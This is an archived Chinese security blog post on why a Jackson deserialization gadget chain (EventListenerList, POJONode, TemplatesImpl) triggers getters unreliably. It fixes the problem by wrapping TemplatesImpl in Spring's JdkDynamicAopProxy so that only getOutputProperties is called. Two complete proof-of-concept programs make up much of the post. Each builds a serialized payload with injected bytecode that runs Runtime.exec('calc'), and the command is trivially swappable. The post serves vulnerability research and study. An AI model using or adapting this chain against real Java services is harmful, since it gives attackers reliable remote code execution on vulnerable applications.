---
title: Jackson中getter触发不稳定问题
author: curlysean
blog_name: CurlySean's Blog
blog_url: https://curlysean.github.io/
source_url: https://curlysean.github.io/2025/08/28/Jackson%E4%B8%ADgetter%E8%A7%A6%E5%8F%91%E4%B8%8D%E7%A8%B3%E5%AE%9A%E9%97%AE%E9%A2%98
published_at: '2025-08-28'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- Jackson
summary: 这里是 CurlySean 的个人技术博客，记录漏洞研究、代码审计与攻防实践，整理可以复现、验证与继续推演的技术细节。
license: 版权归原作者所有
content_hash: sha256:04b16501c80846b34e4a73b02c3302e7be61c1e88f64219a5e5fc3d01a476b2b
---

> **原文标题**：Jackson中getter触发不稳定问题
> **作者 / 博客**：curlysean（[CurlySean's Blog](https://curlysean.github.io/)）
> **原文链接**：<https://curlysean.github.io/2025/08/28/Jackson%E4%B8%ADgetter%E8%A7%A6%E5%8F%91%E4%B8%8D%E7%A8%B3%E5%AE%9A%E9%97%AE%E9%A2%98>
> **发布日期**：2025-08-28 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

FIELD NOTE / 2025

[Java ↗](/categories/Java/)

ON THIS PAGE

发布2025.08.28

更新2025.08.28

阅读**约 4 分钟**

标签**1**

## 前言

最近在分析《高版本JDKSpring原生反序列化链》时，其中有一个知识点为《JACKSON链的不稳定性》，前来学习一下（有个很奇怪很奇怪的事情，为什么我的Jackson链子十分的稳定，`outputProperties`总是第一名……初步猜测为本人电脑环境问题）

## 问题背景

在调用该Jackson链，调用任意类的getter方法时，有时会爆出以下错误（当然我没有这种问题，但我很想有）

```java
com.fasterxml.jackson.databind.JsonMappingException: (was java.lang.NullPointerException) (through reference chain: com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl["stylesheetDOM"])
```

在Jackson链调用`TemplateImpl`类的getter方法时，当`getStylesheetDOM`方法优先级较高时，由于`_sdom`为空，所以会爆出上面的错误

![Jackson中getter触发不稳定问题](./images/01.webp)

在打该Jackson链时，如果`getStylesheetDOM`优先级较高，导致我们攻击失败，由于存在缓存机制，第一次攻击时会创建缓存，在第一次攻击失败后面的攻击就不会再成功，因此解决这个问题是比较必要的

## Jackson链不稳定性问题分析

### 漏洞环境

- SpringBoot 2.7.5
- JDK8u65

### Jackson链的不稳定性原因

#### 发序列化流程

这篇文章中讨论的是Jackson链不稳定性问题，反序列化流程就不过多赘述了，大致流程如下

```java
EventListenerList#readObject --> POJONode#toString --> TemplateImpl#getOutputProperties
```

这里给出一个Poc，师傅们可以自行找一些文章进行学习

```java
public class Poc {
    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass ctClass0 = pool.get("com.fasterxml.jackson.databind.node.BaseJsonNode");
        CtMethod writeReplace = ctClass0.getDeclaredMethod("writeReplace");
        ctClass0.removeMethod(writeReplace);
        ctClass0.toClass();

        CtClass ctClass = pool.makeClass("a");
        CtClass superClass = pool.get(AbstractTranslet.class.getName());
        ctClass.setSuperclass(superClass);
        CtConstructor constructor = new CtConstructor(new CtClass[]{},ctClass);
        constructor.setBody("Runtime.getRuntime().exec(\"calc\");");
        ctClass.addConstructor(constructor);
        byte[] bytes = ctClass.toBytecode();

        Templates templatesImpl = new TemplatesImpl();
        setFieldValue(templatesImpl, "_bytecodes", new byte[][]{bytes});
        setFieldValue(templatesImpl, "_name", "test");
        setFieldValue(templatesImpl, "_tfactory", null);

        //利用 JdkDynamicAopProxy 进行封装使其稳定触发
//        Class<?> clazz = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy");
//        Constructor<?> cons = clazz.getDeclaredConstructor(AdvisedSupport.class);
//        cons.setAccessible(true);
//        AdvisedSupport advisedSupport = new AdvisedSupport();
//        advisedSupport.setTarget(templatesImpl);
//        InvocationHandler handler = (InvocationHandler) cons.newInstance(advisedSupport);
//        Object proxyObj = Proxy.newProxyInstance(clazz.getClassLoader(), new Class[]{Templates.class}, handler);

        POJONode jsonNodes = new POJONode(templatesImpl);

        Vector vector = new Vector<>();
        vector.add(jsonNodes);

        UndoManager undoManager = new UndoManager();
        Field edits = undoManager.getClass().getSuperclass().getDeclaredField("edits");
        edits.setAccessible(true);
        edits.set(undoManager, vector);

        EventListenerList eventListenerList = new EventListenerList();
        setFieldValue(eventListenerList, "listenerList", new Object[]{Class.class,undoManager});

        serialize(eventListenerList);
        unserialize();
    }
    private static void setFieldValue(Object obj, String field, Object arg) throws Exception{
        Field f = obj.getClass().getDeclaredField(field);
        f.setAccessible(true);
        f.set(obj, arg);
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }
    public static void unserialize() throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream("ser.bin"));
        Object obj = ois.readObject();
    }
}
```

#### 根本原因

总的来说就是，在`POJONode#toString`方法调用`TemplateImpl`的getter方法时，三个getter方法的优先级是随机的，而`getStylesheetDOM`方法优先级较高时，会由于`_sdom`值为空，因此抛出异常

在`BeanSerializerBase#serializeFields`方法中打一个断点，在该方法中我们可以看到，三个getter的顺序如下（这里我的顺序并没有随机性的体现，很奇怪）

![Jackson中getter触发不稳定问题](./images/02.webp)

当`outputProperties`优先级高于`stylesheetDOM`时，这个payload才可以打得通

在后面调用了`prop.serializeAsFiled`方法，该方法中就会通过反射调用对应getter方法

![Jackson中getter触发不稳定问题](./images/03.webp)

### 不稳定性问题解决

#### 分析

我们可以通过`JdkDynamicAopProxy`来解决Jackson链的不稳定性问题

在JAVA中，代理对象所能被调用的方法取决于我们所给的接口，而其功能取决于我们所给的handler对象。在我们利用`getDeclareMethods`方法获取其所有方法时，也是根据我们提供的接口获取的

我们可以写一个Demo来测试一下

```java
public class proxy {
    public static void main(String[] args) {

        Object myProxy = Proxy.newProxyInstance(TemplatesImpl.class.getClassLoader(), new Class[]{Templates.class}, new testHandler());
        for (Method m : myProxy.getClass().getDeclaredMethods()) {
            System.out.println(m.getName());
        }
    }
}

class testHandler implements InvocationHandler {

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        return null;
    }
}
```

在`javax.xml.transform.Templates`接口中，只有`newTransformer`和`getOutputProperties`这两个方法，当`Templates`作为我们代理所需的接口时，通过`getDeclaredMethodsgetDeclaredMethods`方法获取的方法只有`newTransfomer`和`getOutputProperties`方法，因此获取的getter方法也只有`getOutputProperties`了

![Jackson中getter触发不稳定问题](./images/04.webp)

假如我们传入该代理时，最后就会对该代理调用`getOutputProperties`方法，对代理调用任意方法时，就会触发该代理对应handler的`invoke`方法，不会走到我们想走到的`getOutputProperties`方法

那么我们就要找到一个handler，他的invoke方法中会执行我们所调用的方法

> JdkDynamicAopProxy 是 Spring 框架中的一个类，它实现了 JDK 动态代理机制，用于创建代理对象来实现面向切面编程（AOP）的功能

我们看到`JdkDynamicAopProxy`的invoke方法中

![Jackson中getter触发不稳定问题](./images/05.webp)

在最后的`AopUtils.invokeJoinpointUsingReflection`方法中，会通过反射执行我们所调用的方法

![Jackson中getter触发不稳定问题](./images/06.webp)

这里的`target`是从`targetSource`中获取的

![Jackson中getter触发不稳定问题](./images/07.webp)

`targetSource`是从`this.advised`中得到的

![Jackson中getter触发不稳定问题](./images/08.webp)

看到`JdkDynamicAopProxy`的构造方法中，可以发现`this.advised`是可控的

因此在构造`JdkDynamicAopProxy`代理时，可以将我们的`TemplateImpl`对象用`AdvisedSupport`进行封装，然后传入`JdkDynamicAopProxy`中

![Jackson中getter触发不稳定问题](./images/09.webp)

由此构造出我们想要的代理对象，构造代码如下

```java
Class<?> clazz = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy");
        Constructor<?> cons = clazz.getDeclaredConstructor(AdvisedSupport.class);
        cons.setAccessible(true);
        AdvisedSupport advisedSupport = new AdvisedSupport();
        advisedSupport.setTarget(templatesImpl);
        InvocationHandler handler = (InvocationHandler) cons.newInstance(advisedSupport);
        Object proxyObj = Proxy.newProxyInstance(clazz.getClassLoader(), new Class[]{Templates.class}, handler);
```

#### POC

整体的POC如下

```java
public class Poc {

    public static void main(String[] args) throws Exception {
        ClassPool pool = ClassPool.getDefault();
        CtClass ctClass0 = pool.get("com.fasterxml.jackson.databind.node.BaseJsonNode");
        CtMethod writeReplace = ctClass0.getDeclaredMethod("writeReplace");
        ctClass0.removeMethod(writeReplace);
        ctClass0.toClass();

        CtClass ctClass = pool.makeClass("a");
        CtClass superClass = pool.get(AbstractTranslet.class.getName());
        ctClass.setSuperclass(superClass);
        CtConstructor constructor = new CtConstructor(new CtClass[]{},ctClass);
        constructor.setBody("Runtime.getRuntime().exec(\"calc\");");
        ctClass.addConstructor(constructor);
        byte[] bytes = ctClass.toBytecode();

        Templates templatesImpl = new TemplatesImpl();
        setFieldValue(templatesImpl, "_bytecodes", new byte[][]{bytes});
        setFieldValue(templatesImpl, "_name", "test");
        setFieldValue(templatesImpl, "_tfactory", null);

        //利用 JdkDynamicAopProxy 进行封装使其稳定触发
        Class<?> clazz = Class.forName("org.springframework.aop.framework.JdkDynamicAopProxy");
        Constructor<?> cons = clazz.getDeclaredConstructor(AdvisedSupport.class);
        cons.setAccessible(true);
        AdvisedSupport advisedSupport = new AdvisedSupport();
        advisedSupport.setTarget(templatesImpl);
        InvocationHandler handler = (InvocationHandler) cons.newInstance(advisedSupport);
        Object proxyObj = Proxy.newProxyInstance(clazz.getClassLoader(), new Class[]{Templates.class}, handler);

        POJONode jsonNodes = new POJONode(proxyObj);

        Vector vector = new Vector<>();
        vector.add(jsonNodes);

        UndoManager undoManager = new UndoManager();
        Field edits = undoManager.getClass().getSuperclass().getDeclaredField("edits");
        edits.setAccessible(true);
        edits.set(undoManager, vector);

        EventListenerList eventListenerList = new EventListenerList();
        setFieldValue(eventListenerList, "listenerList", new Object[]{Class.class,undoManager});

        serialize(eventListenerList);
        unserialize();
    }
    private static void setFieldValue(Object obj, String field, Object arg) throws Exception{
        Field f = obj.getClass().getDeclaredField(field);
        f.setAccessible(true);
        f.set(obj, arg);
    }

    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
    }
    public static void unserialize() throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream("ser.bin"));
        Object obj = ois.readObject();
    }
}
```

使用`JdkDynamicAopProxy`代理后，我们调试到`serializeFileds`方法时，可以看到就只有这一个getter方法了

就算使用原来的 payload打失败了该payload也可以继续使用，无视其缓存机制，因为其最终调用的getter方法只有 `getOutputProperties`

![Jackson中getter触发不稳定问题](./images/10.webp)

[# Jackson](/tags/Jackson/)

[更新一篇
**高版本JDKSpring原生反序列化链**](/2025/08/31/%E9%AB%98%E7%89%88%E6%9C%ACJDKSpring%E5%8E%9F%E7%94%9F%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E9%93%BE/)
[更早一篇
**EventListenerList触发任意toString**](/2025/08/27/EventListenerList%E8%A7%A6%E5%8F%91%E4%BB%BB%E6%84%8FtoString/)
